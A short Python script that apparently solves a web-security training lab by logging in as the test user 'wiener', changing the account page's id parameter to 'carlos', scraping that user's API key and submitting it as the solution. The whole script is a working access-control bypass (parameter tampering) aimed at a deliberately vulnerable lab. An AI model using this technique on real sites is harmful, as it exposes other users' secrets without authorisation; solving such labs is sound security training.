import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

session = requests.Session()

base_url = input("Enter lab URL: ")
# base_url = "https://0ad5005503aec6b781c5714d00e40025.web-security-academy.net"

login_endpoint = "login"

login_url = urljoin(base_url, login_endpoint)

response = session.get(login_url)

soup = BeautifulSoup(response.text, "html.parser")

csrf = soup.find("input", {"name": "csrf"})["value"]

data = {
    "username": "wiener",
    "password": "peter",
    "csrf": csrf
}
print("=" * 60)
print("Logging in as wiener")
response = session.post(login_url, data=data)
print(f"Status Code: {response.status_code}")

print("=" * 60)

print("Changing id parameter from wiener to carlos")
my_account_url = 'my-account?id=carlos'
response = session.get(urljoin(base_url, my_account_url), allow_redirects=False)
soup = BeautifulSoup(response.text, "html.parser")
api_div = soup.find("div", string=lambda text: text and "Your API Key is: " in text)
api_key_string = api_div.get_text(strip=True)
print(api_key_string)
api_key = api_key_string.replace("Your API Key is:", "").strip()
# print(api_key)
print("=" * 60)

print("Submitting the API Key of Carlos as Solution")
data = {
    "answer": api_key
}
submit_endpoint = "/submitSolution"
response = session.post(urljoin(base_url, submit_endpoint), data=data)
if "true" in response.text:
    print("[+] API Key submitted successfully!")
else:
    print("[-] API Key submision failed!")
print("=" * 60)

response = session.get(base_url)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)

